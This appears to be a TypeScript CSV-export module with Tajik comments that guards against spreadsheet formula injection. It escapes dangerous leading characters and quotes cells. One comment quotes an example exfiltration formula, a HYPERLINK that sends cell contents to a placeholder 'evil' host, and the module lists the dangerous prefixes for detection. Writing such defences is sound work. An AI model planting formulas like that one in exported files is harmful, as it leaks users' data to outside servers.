// Содироти CSV бо ҲИМОЯ аз тазриқи формула (CSV formula injection).
//
// *** ЧАРО ИН ФАЙЛ ҶУДО ВА СОФ АСТ ***
// Ҳимоя бояд дар ЯК ҷо бошад ва бе браузер санҷида шавад. Агар ҳар саҳифа
// сатри CSV-и худро месохт, як ҷадвал дер ё зуд ҳимоятро фаромӯш мекард — ва
// маҳз ҳамон ҷадвал ба Excel-и сармуҳандис мерафт.
//
// *** ХАТАРИ ВОҚЕӢ ***
// Excel/LibreOffice/Google Sheets мазмуни катакеро, ки бо `=`, `+`, `-` ё `@`
// сар мешавад, ҳамчун ФОРМУЛА иҷро мекунанд. Матни бегона аз пойгоҳ (номи
// ҳуҷҷат, сабаби рад, эзоҳи ревизия) мустақиман ба CSV меафтад, бинобар ин
// сатри `=HYPERLINK("http://evil/?"&A1,"Кушоед")` дар файли содиршуда ба
// формулаи ҚОБИЛИ ИҶРО табдил меёфт ва мазмуни ҳуҷҷатро ба сервери бегона
// мефиристод. Ҳеҷ гейти backend инро намебинад: сервер сатри тамоман бехатар
// фиристодааст, хатар МАҲЗ дар файли CSV пайдо мешавад.
//
// ҲАЛ (ҳамон тавсияи OWASP): чунин катак ҲАМЕША
//   1) пешванди `'` мегирад — Excel онро ҳамчун МАТН мехонад;
//   2) ба нохунак гирифта мешавад — то пешванд худаш аз ҷониби parser-и
//      «оқил» партофта нашавад ва то ҷудокунанда дар дохили матн зарар назанад.
//
// Табҳо ва бозгашти каретка низ ба ҳамон рӯйхат дохиланд: `\t` ва `\r` дар
// баъзе версияҳои Excel ҳамон роҳи оғози формуларо мекушоянд.

/**
 * Аломатҳое, ки катакро ба формула табдил медиҳанд.
 *
 * Рӯйхат ошкоро аст, на regex-и «ҳама чизи ғайриҳарф»: хонанда бояд бе иҷро
 * кардани код бидонад, ки маҳз кадом аломат хатарнок аст.
 */
export const CSV_FORMULA_PREFIXES = ["=", "+", "-", "@", "\t", "\r"] as const;

/** Ҷудокунандаи пешфарз. Вергул — ҳамон чизе, ки RFC 4180 мегӯяд. */
export const CSV_DELIMITER = ",";

/**
 * Хатти нав ҳамчун CRLF.
 *
 * RFC 4180 маҳз CRLF мехоҳад, ва Excel-и Windows бо `\n`-и танҳо сатрҳоро дар
 * як катак мечаспонад.
 */
export const CSV_NEWLINE = "\r\n";

/**
 * BOM-и UTF-8.
 *
 * Бе он Excel-и Windows файлро дар кодировкаи маҳаллӣ мекушояд ва ҳарфҳои
 * тоҷикӣ/русӣ ба «Ð...» табдил меёбанд. Ин зебоӣ нест: ҳисоботи хондашаванда
 * талаботи бахш аст.
 */
export const CSV_BOM = "﻿";

/** Оё ин сатр ҳангоми кушодан дар Excel ҳамчун формула хонда мешавад? */
export function isFormulaLike(value: string): boolean {
  if (value === "") return false;
  return CSV_FORMULA_PREFIXES.some((prefix) => value.startsWith(prefix));
}

/**
 * Як катакро ба шакли бехатари CSV меорад.
 *
 * Тартиб МУҲИМ аст: аввал пешванди `'` гузошта мешавад, БАЪД escape-и нохунак.
 * Агар баръакс мешуд, худи пешванд ба берун аз нохунак меафтод ва ҳимоя гум
 * мешуд.
 *
 * `null`/`undefined` ба сатри ХОЛӢ табдил меёбанд, на ба «null»: матни
 * «null» дар ҳисобот барои корбар маънои «маълумот ҳаст» дошт.
 */
export function csvCell(value: unknown): string {
  const raw =
    value === null || value === undefined
      ? ""
      : typeof value === "string"
        ? value
        : String(value);

  if (raw === "") return "";

  const dangerous = isFormulaLike(raw);
  const text = dangerous ? `'${raw}` : raw;

  const needsQuotes =
    dangerous ||
    text.includes(CSV_DELIMITER) ||
    text.includes('"') ||
    text.includes("\n") ||
    text.includes("\r");

  if (!needsQuotes) return text;
  return `"${text.replace(/"/g, '""')}"`;
}

/** Як сатри CSV аз катакҳои аллакай бехатар. */
export function csvRow(cells: readonly unknown[]): string {
  return cells.map(csvCell).join(CSV_DELIMITER);
}

/**
 * Ҳуҷҷати пурраи CSV: BOM + сарлавҳа + сатрҳо.
 *
 * Сарлавҳа низ аз ҳамон `csvCell` мегузарад: номи сутун низ метавонад аз
 * луғати тарҷума ояд ва бо `-` сар шавад («— Фоиз»).
 */
export function toCsv(
  headers: readonly string[],
  rows: readonly (readonly unknown[])[]
): string {
  const lines = [csvRow(headers), ...rows.map(csvRow)];
  return CSV_BOM + lines.join(CSV_NEWLINE) + CSV_NEWLINE;
}

/**
 * Номи файли бехатар барои боргирӣ.
 *
 * Ҳама чизи ғайри ҳарф/рақам ба `-` табдил меёбад: номи лоиҳа метавонад `/`,
 * `:` ё нохунак дошта бошад ва браузер чунин файлро ё рад мекунад, ё дар роҳи
 * дигар мегузорад.
 */
export function csvFileName(prefix: string, isoDate: string): string {
  const safePrefix = prefix.replace(/[^a-zA-Z0-9_-]+/g, "-").replace(/^-+|-+$/g, "");
  const safeDate = isoDate.replace(/[^0-9-]/g, "");
  return `${safePrefix || "export"}-${safeDate || "0000-00-00"}.csv`;
}

/**
 * Файлро ба браузер медиҳад.
 *
 * ЧАРО `Blob` + `URL.createObjectURL`, на `data:`-URL: ҳисоботи таҳлил
 * метавонад даҳҳо ҳазор сатр дошта бошад ва `data:`-URL дар Safari ва
 * Firefox ҳадди дарозӣ дорад — файл ХОМӮШОНА бурида мешуд.
 *
 * Функсия ҳангоми набудани `document` (SSR, тест бе jsdom) ҳеҷ кор намекунад
 * ва `false` бармегардонад — даъваткунанда набояд `typeof window`-ро санҷад.
 */
export function downloadCsv(fileName: string, content: string): boolean {
  if (typeof document === "undefined" || typeof URL.createObjectURL !== "function") return false;

  const blob = new Blob([content], { type: "text/csv;charset=utf-8" });
  const url = URL.createObjectURL(blob);
  const link = document.createElement("a");
  link.href = url;
  link.download = fileName;
  link.rel = "noopener";
  document.body.appendChild(link);
  link.click();
  link.remove();
  // Озод кардани хотира: бе ин ҳар содирот як нусхаи пурраи файлро дар
  // хотираи саҳифа мемонд.
  URL.revokeObjectURL(url);
  return true;
}
